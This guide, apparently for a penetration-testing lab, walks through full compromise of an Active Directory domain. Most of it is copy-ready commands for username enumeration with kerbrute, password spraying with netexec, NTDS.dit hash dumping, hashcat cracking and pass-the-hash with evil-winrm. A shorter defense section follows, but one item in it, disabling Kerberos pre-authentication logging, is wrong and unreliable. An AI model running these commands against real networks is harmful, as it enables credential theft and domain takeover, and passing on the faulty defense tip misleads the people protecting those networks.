This comprehensive guide covers a detailed workflow for compromising an Active Directory (AD) environment using various techniques, including username enumeration, password spraying, NTDS.dit extraction, hash cracking, and pass-the-hash attacks. Below are the key steps and commands summarized for quick reference:

### Phase 1: Information Gathering

#### OSINT
- **Objective**: Gather employee names from social media or company websites.
- **Tools**: Social media platforms, company website.

#### Create Targeted Username List
```bash
cat > inlanefreight_targets.txt << EOF
jmarston
john.marston
marston.john
cjohnson
carol.johnson
johnson.carol
jstapleton
jennifer.stapleton
stapleton.jennifer
EOF
```

### Phase 2: Username Enumeration

#### Validate Usernames with Kerbrute
```bash
./kerbrute userenum --dc DC_IP --domain DOMAIN.local inlanefreight_targets.txt -o valid_users.txt
```

### Phase 3: Password Attacks

#### Password Spraying
```bash
netexec smb DC_IP -u valid_users.txt -p 'Password123!' --continue-on-success -d DOMAIN.local
```

### Phase 4: Domain Controller Access

#### Connect to DC with Valid Credentials
```bash
evil-winrm -i DC_IP -u jmarston -p 'Password123!'
```

### Phase 5: NTDS.dit Extraction

#### Extract All Domain Hashes Using NetExec
```bash
netexec smb DC_IP -u jmarston -p 'Password123!' -M ntdsutil
# OR direct extraction:
netexec smb DC_IP -u jmarston -p 'Password123!' --ntds
```

### Phase 6: Hash Cracking

#### Extract Specific User's Hash and Crack It
```bash
grep "jstapleton" ntds_dump.txt | cut -d: -f4 > jstapleton_hash.txt
hashcat -m 1000 jstapleton_hash.txt /usr/share/wordlists/rockyou.txt
```

### Phase 7: Lateral Movement

#### Use Extracted Hash for Lateral Movement
```bash
evil-winrm -i TARGET_IP -u Administrator -H NTHASH
netexec smb DC_IP -u Administrator -H NTHASH --sam
```

## Defense and Detection Strategies

### Preventing Username Enumeration
- **Disable Kerberos pre-authentication logging**
- **Monitor Event ID 4768** for unusual patterns
- **Network monitoring** for Kerberos traffic spikes
- **Rate limiting** on authentication services

### Preventing Password Attacks
- **Strong account lockout policies**
- **Long and complex passwords** required by policy
- **Monitor Event ID 4625** for failed logons
- **Multi-factor authentication** for privileged accounts

### Protecting NTDS.dit
- **Restrict administrative access** to Domain Controllers
- **Monitor VSS creation** and NTDS file access
- **File integrity monitoring** on critical AD files
- **Backup encryption** and secure storage

### Detecting Pass-the-Hash
- **Monitor for logons** with unusual patterns
- **Detect lateral movement** between systems
- **Hash rotation** for service accounts
- **Privileged Access Workstations (PAWs)**

## Quick Reference Commands

### Username Enumeration
```bash
./kerbrute userenum --dc DC_IP --domain DOMAIN.local usernames.txt -v -o valid_users.txt
```

### Password Spraying
```bash
netexec smb DC_IP -u valid_users.txt -p 'Password123!' --continue-on-success -d DOMAIN.local
```

### NTDS.dit Extraction
```bash
netexec smb DC_IP -u USER -p PASS -d DOMAIN.local -M ntdsutil
# OR direct extraction:
netexec smb DC_IP -u USER -p PASS -d DOMAIN.local --ntds
```

### Hash Cracking
```bash
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt
```

### Pass-the-Hash
```bash
evil-winrm -i TARGET_IP -u Administrator -H NTHASH
```

---

**Key Takeaways:**
1. **OSINT is critical**: Real employee names lead to valid usernames.
2. **Username enumeration first**: Validate targets before password attacks.
3. **Password spraying > brute force**: Less likely to trigger lockouts.
4. **NTDS.dit = domain ownership**: Every account's hash in one file.
5. **Pass-the-Hash when cracking fails**: Hashes are often as good as passwords.
6. **Domain Admin = total compromise**: Can access any system in the domain.

**Remember**: The goal is demonstrating complete domain compromise and business impact! 🏆